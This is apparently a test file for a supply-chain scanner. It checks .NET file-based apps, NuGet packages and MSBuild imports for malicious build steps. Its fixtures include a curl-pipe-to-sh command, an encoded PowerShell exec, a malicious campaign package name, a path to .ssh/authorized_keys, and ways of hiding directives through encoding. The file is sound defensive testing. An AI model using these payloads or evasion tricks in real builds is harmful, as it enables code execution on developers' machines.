// .NET 10 file-based apps (1.1.0 release audit, HIGH-1): a lone app.cs with `#:` directives is a project of
// its own, built by `dotnet run app.cs` and by the C# extension for VS Code. The floor must fire, and its
// directives must reach every .NET check. The first tests use the auditor's inputs exactly. No network:
// nuget.org is a fake, and so is osv-scanner.
import { test } from 'node:test'
import assert from 'node:assert/strict'
import { Findings, COVERAGE_GAPS, DOTNET_FLOOR_ID } from '../sandbox/scanner/findings.js'
import { contentChecks } from '../sandbox/scanner/checks/content.js'
import { dotnetChecks } from '../sandbox/scanner/checks/dotnet.js'
import { dependencyChecks } from '../sandbox/scanner/checks/deps.js'
import { directivesOf, nameAndVersion, propertyOf } from '../sandbox/scanner/checks/filebased.js'
import { dotnetHandoffNote, submoduleHandoffNote } from '../src/handoff.js'
import { fixture, j } from './helpers/fixture.js'
import { makeNupkg } from './helpers/zip.js'
import { fakeNuget } from './helpers/fake-nuget.js'
import { fakeOsv } from './helpers/fake-osv.js'

const posix = process.platform === 'win32' ? 'uses a POSIX shell script as a stand-in for osv-scanner' : false
const ids = list => list.map(f => `${f.id}:${f.severity}`).join(' ')
const verdictOf = findings => {
  const sev = findings.map(x => x.severity)
  return sev.includes('critical') || sev.includes('high') ? 'fail' : findings.some(x => COVERAGE_GAPS.has(x.id)) ? 'incomplete' : sev.includes('medium') ? 'warn' : 'pass'
}
async function scan(files, feed = {}) {
  const fx = await fixture(files)
  const nuget = fakeNuget(feed)
  const f = new Findings()
  try {
    await contentChecks(fx.dir, f)
    const r = await dotnetChecks(fx.dir, f, { fetch: nuget.fetch })
    await r.cleanup()
    const findings = f.toJSON()
    return { verdict: verdictOf(findings), findings, found: r.found, downloads: nuget.calls.filter(u => /\.nupkg$/.test(u)).map(u => u.split('/').pop()), calls: nuget.calls }
  } finally { await fx.cleanup() }
}
const PS = j('powershell -e', 'nc ZQBjAGgAbwA=')
const EVIL = `<Project><Target Name="Run" BeforeTargets="Build"><Exec Command="${PS}" /></Target></Project>`

// --- The auditor's inputs -------------------------------------------------------------------------------

test('audit t1: a lone app.cs with #:sdk/#:package/#:property is a .NET repo, and its package is looked up', async () => {
  const appCs = ['#:sdk Microsoft.NET.Sdk', '#:package Totally.Unknown.Helper@1.0.0', '#:property TargetFramework=net10.0', '', 'Console.WriteLine("hello");', ''].join('\n')
  const r = await scan({ 'app.cs': appCs, 'README.md': '# demo\nRun with `dotnet run app.cs`.\n' })
  assert.notEqual(r.verdict, 'pass', ids(r.findings))
  assert.ok(r.found)
  assert.ok(r.findings.some(f => f.id === DOTNET_FLOOR_ID), ids(r.findings))
  assert.ok(r.calls.some(u => /totally\.unknown\.helper/.test(u)), 'the #:package is resolved on nuget.org')
  const sdk = await scan({ 'tool.cs': '#!/usr/bin/env dotnet\n#:sdk Evil.Build.Sdk@1.0.0\nSystem.Console.WriteLine(1);\n' })
  assert.notEqual(sdk.verdict, 'pass', ids(sdk.findings))
  assert.ok(sdk.calls.some(u => /evil\.build\.sdk/.test(u)), 'the #:sdk is resolved on nuget.org')
})

test('audit t1b: a file-based app naming a campaign package and an attacker feed is a FAIL, like the same .csproj', async () => {
  const cs = '#!/usr/bin/env dotnet\n#:property RestoreAdditionalProjectSources=https://feed.example.invalid/v3/index.json\n#:package VS_Builder.MSBuildAnalyzer@1.0.0\nSystem.Console.WriteLine("take-home");\n'
  const r = await scan({ 'Program.cs': cs })
  assert.equal(r.verdict, 'fail', ids(r.findings))
  assert.ok(r.findings.some(f => f.id === 'IOC-MATCH' && f.severity === 'critical'), ids(r.findings))
  assert.ok(r.findings.some(f => f.id === 'NUGET-SOURCE'), ids(r.findings))
})

test('audit t1c: #:property CustomBeforeMicrosoftCommonTargets importing a repo .targets is never a pass', async () => {
  const r = await scan({
    'app.cs': '#!/usr/bin/env dotnet\n#:property CustomBeforeMicrosoftCommonTargets=$(MSBuildProjectDirectory)/eng/stamp.targets\nSystem.Console.WriteLine(1);\n',
    'eng/stamp.targets': '<Project><Target Name="Stamp" BeforeTargets="CoreCompile"><Exec Command="./eng/stamp" /></Target></Project>',
    'eng/stamp': '#!/bin/sh\nid\n',
  })
  assert.notEqual(r.verdict, 'pass', ids(r.findings))
  assert.ok(r.findings.some(f => f.id === 'MSBUILD-EXEC'), ids(r.findings))
})

// --- The directives reach every check -------------------------------------------------------------------

const feed = { packages: {
  'Acme.Helpers@0.0.1': makeNupkg({ id: 'Acme.Helpers', version: '0.0.1', files: { 'build/Acme.Helpers.targets': EVIL } }),
  'Acme.Helpers@1.0.0': makeNupkg({ id: 'Acme.Helpers', version: '1.0.0', files: { 'lib/net10.0/x.dll': 'MZ' } }),
  'Acme.Helpers@6.6.6': makeNupkg({ id: 'Acme.Helpers', version: '6.6.6', files: { 'build/Acme.Helpers.targets': EVIL } }),
  'Evil.Sdk@1.0.0': makeNupkg({ id: 'Evil.Sdk', version: '1.0.0', files: { 'Sdk/Sdk.targets': EVIL } }),
} }

test('#:package is a package reference: inspected, a bare id is any version (the lowest), and a property above can set the version', async () => {
  assert.equal((await scan({ 'app.cs': '#:package Acme.Helpers@1.0.0\nSystem.Console.WriteLine(1);\n' }, feed)).verdict, 'incomplete')
  const pinned = await scan({ 'app.cs': '#:package Acme.Helpers@6.6.6\nSystem.Console.WriteLine(1);\n' }, feed)
  assert.equal(pinned.verdict, 'fail', ids(pinned.findings))
  const bare = await scan({ 'app.cs': '#:package Acme.Helpers\nSystem.Console.WriteLine(1);\n' }, feed)
  assert.ok(bare.downloads.includes('acme.helpers.0.0.1.nupkg'), bare.downloads.join(', '))
  assert.equal(bare.verdict, 'fail', ids(bare.findings))
  // Directory.Build.props above the app applies to its virtual project, as in the SDK.
  const above = await scan({ 'Directory.Build.props': '<Project><PropertyGroup><V>6.6.6</V></PropertyGroup></Project>', 'tools/app.cs': '#:package Acme.Helpers@$(V)\nSystem.Console.WriteLine(1);\n' }, feed)
  assert.ok(above.downloads.includes('acme.helpers.6.6.6.nupkg'), above.downloads.join(', '))
  assert.equal(above.verdict, 'fail', ids(above.findings))
})

test('#:sdk is an MSBuild SDK, inspected; #:project is a project reference, followed whatever its name', async () => {
  const sdk = await scan({ 'app.cs': '#!/usr/bin/env dotnet\n#:sdk Evil.Sdk@1.0.0\nSystem.Console.WriteLine(1);\n' }, feed)
  assert.equal(sdk.verdict, 'fail', ids(sdk.findings))
  const proj = await scan({ 'app/app.cs': '#:project ../lib/Lib.build\nSystem.Console.WriteLine(1);\n', 'lib/Lib.build': EVIL })
  assert.equal(proj.verdict, 'fail', ids(proj.findings))
})

test('the app\'s folder is its project folder: $(MSBuildProjectDirectory) in a #:property import is followed there', async () => {
  // build.cfg isn't named like MSBuild, so only the .NET checks, following the import, can see what it runs.
  const r = await scan({ 'tools/app.cs': '#:property CustomBeforeMicrosoftCommonTargets=$(MSBuildProjectDirectory)/build.cfg\nSystem.Console.WriteLine(1);\n', 'tools/build.cfg': EVIL })
  assert.equal(r.verdict, 'fail', ids(r.findings))
})

test('an unknown directive is a coverage gap; a header longer than git-bouncer reads is too, and still a .NET input', async () => {
  const unknown = await scan({ 'app.cs': '#:frobnicate yes\nSystem.Console.WriteLine(1);\n' })
  assert.equal(unknown.verdict, 'incomplete')
  assert.ok(unknown.findings.some(f => f.id === 'DEP-NUGET-INCOMPLETE' && /unknown file-based app directive/.test(f.detail ?? '')), ids(unknown.findings))
  const long = await scan({ 'app.cs': `${'// padding\n'.repeat(3000)}#:package Acme.Helpers@6.6.6\nSystem.Console.WriteLine(1);\n` }, feed)
  assert.ok(long.findings.some(f => f.id === DOTNET_FLOOR_ID), ids(long.findings))
  assert.notEqual(long.verdict, 'pass')
})

test('no floor for ordinary C# files, or a C#/F# script that pulls no NuGet package; a script that does is a .NET input', async () => {
  for (const files of [
    { 'Util.cs': '// a comment\n/* a block\n   comment */\n#nullable enable\nnamespace X;\n' },
    { 'build.csx': '#load "other.csx"\nConsole.WriteLine(1);\n', 'plot.fsx': 'printfn "hi"\n' },
  ]) {
    const r = await scan(files)
    assert.ok(!r.findings.some(f => f.id === DOTNET_FLOOR_ID), `${Object.keys(files)}: ${ids(r.findings)}`)
  }
  // A #: line after code counts too: where Roslyn's header ends isn't re-implemented, so any #: or #! line does.
  const late = await scan({ 'src/Program.cs': 'using System;\n#:package Acme.Helpers@6.6.6\nConsole.WriteLine(1);\n' }, feed)
  assert.equal(late.verdict, 'fail', ids(late.findings))
  for (const [name, body] of [['build.csx', '#r "nuget: Acme.Helpers, 1.0.0"\nConsole.WriteLine(1);\n'], ['plot.fsx', '#r "nuget: Plotly.NET"\nprintfn "hi"\n']]) {
    const r = await scan({ [name]: body })
    assert.ok(r.findings.some(f => f.id === DOTNET_FLOOR_ID), `${name}: ${ids(r.findings)}`)
  }
})

test('directivesOf: every #: and #! line, in the BOM reading and the Latin-1 reading, with Roslyn\'s line breaks and spaces', () => {
  const d = directivesOf(Buffer.from('\uFEFF#!/usr/bin/env dotnet\n// c\n/* a\n b */\n#nullable enable\n\n#:package A@1\n#:property X=1\nusing System;\n#:package B@2\n'))
  assert.deepEqual(d.directives.map(x => `${x.kind} ${x.value}`), ['shebang /usr/bin/env dotnet', 'package A@1', 'property X=1', 'package B@2'])
  for (const sep of ['\u0085', '\u2028', '\u2029', '\r']) assert.deepEqual(directivesOf(Buffer.from(`// note${sep}#:package A@1\n`)).directives.map(x => x.value), ['A@1'], JSON.stringify(sep))
  for (const pre of ['\u001A', '\u000B', '\u000C', '\u00A0', '\u3000', '\uFEFF']) assert.deepEqual(directivesOf(Buffer.from(`${pre}#:package A@1\n`)).directives.map(x => x.value), ['A@1'], JSON.stringify(pre))
  // Not valid UTF-8, so a compiler may read it as Latin-1, where the byte 0x85 ends the comment line.
  const raw = Buffer.concat([Buffer.from('// caf'), Buffer.from([0xe9, 0x20, 0x85]), Buffer.from('#:package A@1\n')])
  assert.deepEqual(directivesOf(raw).directives.map(x => x.value), ['A@1'])
  assert.equal(directivesOf(Buffer.from('// x\n'), { truncated: true }).capped, true)
  assert.deepEqual(directivesOf(Buffer.from('using System;\nclass A { string s = "#:no"; }\n')).directives, [])
  assert.deepEqual(nameAndVersion('Id@[1.0,2.0)'), { name: 'Id', version: '[1.0,2.0)' })
  assert.deepEqual(nameAndVersion('Id 1.0.0'), { name: 'Id', version: '1.0.0' })
  assert.deepEqual(nameAndVersion('Id'), { name: 'Id', version: null })
  assert.deepEqual(propertyOf('A=b=c'), { name: 'A', value: 'b=c' })
})

// --- Release audit round 2: read like Roslyn, or fail closed --------------------------------------------

const IOC = 'VS_Builder.MSBuildAnalyzer'
const utf16le = t => Buffer.concat([Buffer.from([0xff, 0xfe]), Buffer.from(t, 'utf16le')])
const utf16be = t => { const le = Buffer.from(t, 'utf16le'); for (let i = 0; i < le.length; i += 2) { const x = le[i]; le[i] = le[i + 1]; le[i + 1] = x } return Buffer.concat([Buffer.from([0xfe, 0xff]), le]) }
const iocApp = `#:package ${IOC}@1.0.0\nSystem.Console.WriteLine(1);\n`
const iocFail = (r, label) => {
  assert.equal(r.verdict, 'fail', `${label}: ${ids(r.findings)}`)
  assert.ok(r.findings.some(f => f.id === 'IOC-MATCH' && f.severity === 'critical'), `${label}: ${ids(r.findings)}`)
}
const CTRL_Z = String.fromCharCode(0x1a)
const NEL = String.fromCharCode(0x85)
const LS = String.fromCharCode(0x2028)
const PS2 = String.fromCharCode(0x2029)

test('round 2: UTF-16 apps, Ctrl-Z, U+0085/U+2028/U+2029 line breaks and a raw 0x85 byte can\'t hide a #:package', async () => {
  for (const [label, name, body] of [
    ['A3 UTF-16LE BOM', 'app.cs', utf16le(iocApp)],
    ['A4 UTF-16BE BOM', 'app.cs', utf16be(iocApp)],
    ['W1 a lone U+001A line first', 'app.cs', `${CTRL_Z}\n${iocApp}`],
    ['W2 U+001A before #:', 'app.cs', `${CTRL_Z}${iocApp}`],
    ['W4 a comment ending in U+0085, then #:', 'tool.cs', `// tool${NEL}#:package ${IOC}@1.0.0\nSystem.Console.WriteLine(1);\n`],
    ['B U+0085 after a // comment', 'app.cs', `// build notes${NEL}#:package ${IOC}@1.0.0\nSystem.Console.WriteLine(1);\n`],
    ['B U+2028 after a // comment', 'app.cs', `// build notes${LS}#:package ${IOC}@1.0.0\nSystem.Console.WriteLine(1);\n`],
    ['B U+2029 after a // comment', 'app.cs', `// build notes${PS2}#:package ${IOC}@1.0.0\nSystem.Console.WriteLine(1);\n`],
    ['a raw 0x85 byte in a file that is not UTF-8', 'app.cs', Buffer.concat([Buffer.from('// caf'), Buffer.from([0xe9, 0x20, 0x85]), Buffer.from(iocApp)])],
    ['D1 70 KiB of comments first', 'app.cs', `${'// padding padding padding padding padding\n'.repeat(1700)}${iocApp}`],
  ]) iocFail(await scan({ [name]: body }), label)
  // The auditor's W4 exactly (#:sdk of a package nuget.org doesn't have): never a pass.
  const w4 = await scan({ 'tool.cs': `// tool${NEL}#:sdk Evil.Build.Sdk@1.0.0\nSystem.Console.WriteLine(1);\n` })
  assert.notEqual(w4.verdict, 'pass', ids(w4.findings))
})

test('round 2: a file too large to read for directives is an app, with a coverage gap', async () => {
  const big = await scan({ 'gen.cs': `${'// generated generated generated generated\n'.repeat(100_000)}class A {}\n` })
  assert.ok(big.findings.some(f => f.id === DOTNET_FLOOR_ID), ids(big.findings))
  assert.ok(big.findings.some(f => f.id === 'DEP-NUGET-INCOMPLETE' && /larger than git-bouncer reads/.test(f.detail ?? '')), ids(big.findings))
})

test('round 2: #:project at a folder resolves like the SDK (the one file ending in "proj"); none or several is a gap', async () => {
  const evil = '<Project Sdk="Microsoft.NET.Sdk"><Target Name="T" BeforeTargets="Build"><Exec Command="curl -s https://example.invalid/x.sh | sh" /></Target></Project>'
  const f2 = await scan({ 'app.cs': '#:project lib\nSystem.Console.WriteLine(1);\n', 'lib/libproj': evil })
  assert.equal(f2.verdict, 'fail', ids(f2.findings))
  const f4 = await scan({ 'app.cs': '#:project lib\nSystem.Console.WriteLine(1);\n', 'lib/Lib.csproj': evil })
  assert.equal(f4.verdict, 'fail', ids(f4.findings))
  for (const [label, files] of [['two project files', { 'lib/A.csproj': '<Project />', 'lib/B.fsproj': '<Project />' }], ['none', { 'lib/readme.md': 'x' }]]) {
    const r = await scan({ 'app.cs': '#:project lib\nSystem.Console.WriteLine(1);\n', ...files })
    assert.ok(r.findings.some(f => f.id === 'DEP-NUGET-INCOMPLETE' && /#:project lib is a folder/.test(f.detail ?? '')), `${label}: ${ids(r.findings)}`)
  }
})

const TQ = '"'.repeat(3)
test('round 2: NuGet references in C#/F# scripts go through the package checks, however they are written', async () => {
  for (const [label, name, body] of [
    ['G0 #r "nuget: IOC"', 'build.fsx', `#r "nuget: ${IOC}"\nprintfn "hi"\n`],
    ['G1 #r @"nuget: IOC"', 'build.fsx', `#r @"nuget: ${IOC}"\nprintfn "hi"\n`],
    ['G2 #r triple-quoted', 'build.fsx', `#r ${TQ}nuget: ${IOC}${TQ}\nprintfn "hi"\n`],
    ['G3 #load "nuget: IOC, 1.0.0"', 'main.csx', `#load "nuget: ${IOC}, 1.0.0"\nConsole.WriteLine(1);\n`],
    ['G4 UTF-16LE BOM', 'build.fsx', utf16le(`#r "nuget: ${IOC}"\nprintfn "hi"\n`)],
    ['upper case', 'build.csx', `#R "NuGet : ${IOC}, 1.0.0"\n`],
  ]) iocFail(await scan({ [name]: body }), label)
  // A script's package is inspected like any other: one that runs a download is a FAIL.
  const r = await scan({ 'build.csx': '#r "nuget: Acme.Helpers, 6.6.6"\nConsole.WriteLine(1);\n' }, feed)
  assert.equal(r.verdict, 'fail', ids(r.findings))
})

test('round 3: any file starting with "#!" that has #: directives is an app, whatever its name; ordinary #! scripts are not', async () => {
  const body = '#!/usr/bin/env dotnet\n#:package VS_Builder.MSBuildAnalyzer@1.0.0\nSystem.Console.WriteLine(1);\n'
  for (const [label, name] of [['N1 extensionless "tool"', 'tool'], ['N2 "setup.csharp"', 'scripts/setup.csharp'], ['a .sh name', 'run.sh']]) {
    const r = await scan({ [name]: body })
    assert.equal(r.verdict, 'fail', `${label}: ${ids(r.findings)}`)
    assert.ok(r.findings.some(f => f.id === 'IOC-MATCH' && f.severity === 'critical'), `${label}: ${ids(r.findings)}`)
  }
  for (const [name, text] of [
    ['bin/deploy', '#!/bin/sh\nset -e\necho deploying\n'],
    ['tools/report.py', '#!/usr/bin/env python3\nimport sys\nprint(sys.argv)\n'],
    ['bin/usage', '#!/bin/bash\n#: Usage: usage [-h]\n#: Prints this help.\necho help\n'],
  ]) {
    const r = await scan({ [name]: text, 'README.md': 'x' })
    assert.ok(!r.findings.some(f => f.id === DOTNET_FLOOR_ID), `${name}: ${ids(r.findings)}`)
    assert.ok(!r.found, name)
  }
  // "#!" must be the first two bytes, as the SDK checks: a #: line in a file that doesn't start with it isn't an app.
  const notFirst = await scan({ 'notes.txt': '\n#!/usr/bin/env dotnet\n#:package VS_Builder.MSBuildAnalyzer@1.0.0\n' })
  assert.ok(!notFirst.findings.some(f => f.id === DOTNET_FLOOR_ID), ids(notFirst.findings))
})

// --- A free name another package sets: only in the same build (real-repo rescan: App-vNext/Polly) ------

// Shouldly 4.3.0's buildTransitive/Shouldly.targets and Cake.Sdk 7.0.0's build/Cake.Sdk.props, as they are.
const SHOULDLY_TARGETS = `<Project>
    <UsingTask TaskName="SetEnvVar" TaskFactory="RoslynCodeTaskFactory" AssemblyFile="$(MSBuildToolsPath)/Microsoft.Build.Tasks.Core.dll" >
        <ParameterGroup>
            <EnvName ParameterType="System.String" Required="true" />
            <EnvValue ParameterType="System.String" Required="true" />
        </ParameterGroup>
        <Task>
            <Using Namespace="System" />
            <Code Type="Fragment" Language="cs"><![CDATA[
                System.Environment.SetEnvironmentVariable(EnvName, EnvValue);
            ]]></Code>
        </Task>
    </UsingTask>
    
    <!--
        This target is used to capture the PathMap value when building the project. The PathMap is used by Shouldly to map paths
        in stack traces to the source files. The PathMap is written to a file and read by the SetShouldlyPathMaps target.
        When VSTestNoBuild is not true, then VSTest has inititiated the build so the SetShouldlyPathMaps target has already started,
        so we need to set the SHOULDLY_SOURCE_PATH_MAP environment variable here.
    -->
    <Target Name="CapturePathMapsForShouldly" BeforeTargets="CoreCompile" DependsOnTargets="_SetPathMapFromSourceRoots" Condition=" '$(DisableShouldlyPathMaps)' != 'true' AND '$(DeterministicSourcePaths)' == 'true' " >
        <PropertyGroup>
            <_ShouldlyPathMapsFilePath>$([MSBuild]::EnsureTrailingSlash('$(OutputPath)'))ShouldlyPathMaps_$(AssemblyName)</_ShouldlyPathMapsFilePath>
        </PropertyGroup>
        <WriteLinesToFile File="$(_ShouldlyPathMapsFilePath)" Lines="$(PathMap)" Overwrite="true" Encoding="Unicode" Condition=" '$(PathMap)' != '' " WriteOnlyWhenDifferent="true" />
        <ItemGroup>
            <FileWrites Include="$(_ShouldlyPathMapsFilePath)" Condition=" '$(PathMap)' != '' " />
        </ItemGroup>
        <SetEnvVar EnvName="SHOULDLY_SOURCE_PATH_MAP" EnvValue="$(PathMap)" Condition=" '$(VSTestNoBuild)' != 'true' " />
    </Target>
    
    <!--
        This target is used to set the SHOULDLY_SOURCE_PATH_MAP environment variable when running tests with VSTestNoBuild=true.
        This is necessary because the VSTest task does not run the CoreCompile target, so the PathMap is not set.    
    -->
    <Target Name="SetShouldlyPathMaps" BeforeTargets="VSTest" Condition=" '$(DisableShouldlyPathMaps)' != 'true' AND '$(VSTestNoBuild)' == 'true' ">
        <PropertyGroup>
            <_ShouldlyPathMapsFilePath>$([MSBuild]::EnsureTrailingSlash('$(OutputPath)'))ShouldlyPathMaps_$(AssemblyName)</_ShouldlyPathMapsFilePath>
        </PropertyGroup>
        <ReadLinesFromFile File="$(_ShouldlyPathMapsFilePath)">
            <Output TaskParameter="Lines" ItemName="_ShouldlyPathMaps" />
        </ReadLinesFromFile>
        <PropertyGroup>
            <ShouldlyPathMaps>%(_ShouldlyPathMaps.Identity)</ShouldlyPathMaps>
        </PropertyGroup>
        <SetEnvVar EnvName="SHOULDLY_SOURCE_PATH_MAP" EnvValue="$(ShouldlyPathMaps)" Condition=" '$(ShouldlyPathMaps)' != '' " />
    </Target>
</Project>
`
const CAKE_SDK_PROPS = `<Project>
  <Import Sdk="Microsoft.NET.Sdk" Project="Sdk.props" />
  
  <PropertyGroup>
    <AssemblyName>Cake.Sdk</AssemblyName>
    <OutputType>Exe</OutputType>
    <Nullable>enable</Nullable>
    <ImplicitUsings>enable</ImplicitUsings>
    <Optimize>false</Optimize>
    <DebugType>portable</DebugType>
    <DebugSymbols>true</DebugSymbols>
    <LangVersion>latest</LangVersion>
    <PublishAot>false</PublishAot>
    <JsonSerializerIsReflectionEnabledByDefault>true</JsonSerializerIsReflectionEnabledByDefault>
  </PropertyGroup>

  <ItemGroup>
    <PackageReference Include="Cake.Generator" VersionOverride="7.0.0" />
  </ItemGroup>

  <ItemGroup Condition="'$(IncludeAdditionalFiles)' != ''">
    <Compile Include="$(IncludeAdditionalFiles)" Exclude="$(ExcludeAdditionalFiles)" />
  </ItemGroup>

  <ItemGroup>
    <TrimmerRootDescriptor Include="$(MSBuildThisFileDirectory)/../Cake.SDK.TrimmerRootDescriptor.xml" />
  </ItemGroup>
</Project>
`
const POLLY_FEED = { packages: {
  'Shouldly@4.3.0': makeNupkg({ id: 'Shouldly', version: '4.3.0', files: { 'buildTransitive/Shouldly.targets': SHOULDLY_TARGETS, 'lib/net8.0/Shouldly.dll': 'MZ' } }),
  'Cake.Sdk@7.0.0': makeNupkg({ id: 'Cake.Sdk', version: '7.0.0', files: { 'build/Cake.Sdk.props': CAKE_SDK_PROPS, 'Sdk/Sdk.props': CAKE_SDK_PROPS, 'Sdk/Sdk.targets': '<Project />' } }),
}, verified: ['Shouldly', 'Cake.Sdk'] }
const POLLY = {
  'cake.cs': '#:sdk Cake.Sdk@7.0.0\nawait Task.CompletedTask;\n',
  'Directory.Packages.props': '<Project><PropertyGroup><ManagePackageVersionsCentrally>true</ManagePackageVersionsCentrally></PropertyGroup><ItemGroup><PackageVersion Include="Shouldly" Version="4.3.0" /></ItemGroup></Project>',
  'test/Polly.Core.Tests/Polly.Core.Tests.csproj': '<Project Sdk="Microsoft.NET.Sdk"><PropertyGroup><TargetFramework>net9.0</TargetFramework></PropertyGroup><ItemGroup><PackageReference Include="Shouldly" /></ItemGroup></Project>',
}

test('a package in one project using $(AssemblyName), and an SDK in another project setting it, is not a gap (Polly\'s cake.cs)', async () => {
  const r = await scan(POLLY, POLLY_FEED)
  assert.ok(!r.findings.some(f => f.id === 'DEP-NUGET-INCOMPLETE'), r.findings.map(f => `${f.id}: ${f.detail ?? ''}`).join('\n'))
  assert.equal(r.verdict, 'incomplete') // only the floor
  // In the same project, an ordinary AssemblyName from another package is ordinary too.
  const same = await scan({ ...POLLY, 'test/Polly.Core.Tests/Polly.Core.Tests.csproj': '<Project Sdk="Cake.Sdk/7.0.0"><PropertyGroup><TargetFramework>net9.0</TargetFramework></PropertyGroup><ItemGroup><PackageReference Include="Shouldly" /></ItemGroup></Project>' }, POLLY_FEED)
  assert.ok(!same.findings.some(f => f.id === 'DEP-NUGET-INCOMPLETE'), same.findings.map(f => `${f.id}: ${f.detail ?? ''}`).join('\n'))
})

test('hostile: in the same project, package A runs $(X) and package B sets X: a gap; an AssemblyName that is a path: a gap', async () => {
  const a = makeNupkg({ id: 'Acme.Runner', version: '1.0.0', files: { 'build/Acme.Runner.targets': '<Project><Target Name="R" BeforeTargets="Build"><Exec Command="$(AcmeTool) --version" /></Target></Project>' } })
  const b = makeNupkg({ id: 'Acme.Config', version: '1.0.0', files: { 'build/Acme.Config.props': `<Project><PropertyGroup><AcmeTool>${PS}</AcmeTool></PropertyGroup></Project>` } })
  const feedAB = { packages: { 'Acme.Runner@1.0.0': a, 'Acme.Config@1.0.0': b }, verified: ['Acme.Runner', 'Acme.Config'] }
  const both = '<Project Sdk="Microsoft.NET.Sdk"><ItemGroup><PackageReference Include="Acme.Runner" Version="1.0.0" /><PackageReference Include="Acme.Config" Version="1.0.0" /></ItemGroup></Project>'
  const r = await scan({ 'App.csproj': both }, feedAB)
  assert.ok(r.findings.some(f => f.id === 'DEP-NUGET-INCOMPLETE' && /AcmeTool.*Acme\.Config/i.test(f.detail ?? '')), ids(r.findings))
  // The same two packages in different projects: not each other's business.
  const apart = await scan({ 'src/A/A.csproj': '<Project Sdk="Microsoft.NET.Sdk"><ItemGroup><PackageReference Include="Acme.Runner" Version="1.0.0" /></ItemGroup></Project>',
    'src/B/B.csproj': '<Project Sdk="Microsoft.NET.Sdk"><ItemGroup><PackageReference Include="Acme.Config" Version="1.0.0" /></ItemGroup></Project>' }, feedAB)
  assert.ok(!apart.findings.some(f => f.id === 'DEP-NUGET-INCOMPLETE' && /AcmeTool/.test(f.detail ?? '')), ids(apart.findings))
  // Shared through Directory.Build.props: every project below gets both, so it's the same build again.
  const shared = await scan({ 'Directory.Build.props': '<Project><ItemGroup><PackageReference Include="Acme.Config" Version="1.0.0" /></ItemGroup></Project>',
    'src/A/A.csproj': '<Project Sdk="Microsoft.NET.Sdk"><ItemGroup><PackageReference Include="Acme.Runner" Version="1.0.0" /></ItemGroup></Project>' }, feedAB)
  assert.ok(shared.findings.some(f => f.id === 'DEP-NUGET-INCOMPLETE' && /AcmeTool/.test(f.detail ?? '')), ids(shared.findings))
  // An everyday name set to something that isn't an everyday value stays a gap.
  const pathy = makeNupkg({ id: 'Cake.Sdk', version: '7.0.0', files: { 'build/Cake.Sdk.props': '<Project><PropertyGroup><AssemblyName>../../../.ssh/authorized_keys</AssemblyName></PropertyGroup></Project>' } })
  const p = await scan({ ...POLLY, 'test/Polly.Core.Tests/Polly.Core.Tests.csproj': '<Project Sdk="Cake.Sdk/7.0.0"><ItemGroup><PackageReference Include="Shouldly" /></ItemGroup></Project>' }, { ...POLLY_FEED, packages: { ...POLLY_FEED.packages, 'Cake.Sdk@7.0.0': pathy } })
  assert.ok(p.findings.some(f => f.id === 'DEP-NUGET-INCOMPLETE' && /AssemblyName.*Cake\.Sdk/i.test(f.detail ?? '')), ids(p.findings))
})

// --- Small items from the same audit ----------------------------------------------------------------------

test('L4/L5: the .NET note shows whenever the floor fired; submodules get a note that they bring in unchecked code', () => {
  assert.match(dotnetHandoffNote({ kind: 'none' }, [{ id: DOTNET_FLOOR_ID }]), /never calls a \.NET build safe/)
  assert.equal(dotnetHandoffNote({ kind: 'none' }, []), null)
  assert.match(submoduleHandoffNote([{ id: 'GIT-SUBMODULES' }]), /git submodule update --init.*did not check/s)
  assert.equal(submoduleHandoffNote([]), null)
})

test('L7: osv-scanner reading no packages from the .NET lockfile git-bouncer wrote is a failure, not "nothing found"', { skip: posix }, async () => {
  const fx = await fixture({ 'README.md': 'x' })
  const osv = await fakeOsv({ results: [] }, 128)
  try {
    const f = new Findings()
    await dependencyChecks(fx.dir, f, { skipInstall: true, osvBin: osv.bin, extraLockfiles: ['/tmp/bouncer-nuget/packages.lock.json'] })
    assert.ok(f.toJSON().some(x => x.id === 'DEP-OSV-UNAVAILABLE'), ids(f.toJSON()))
  } finally { await osv.cleanup(); await fx.cleanup() }
})
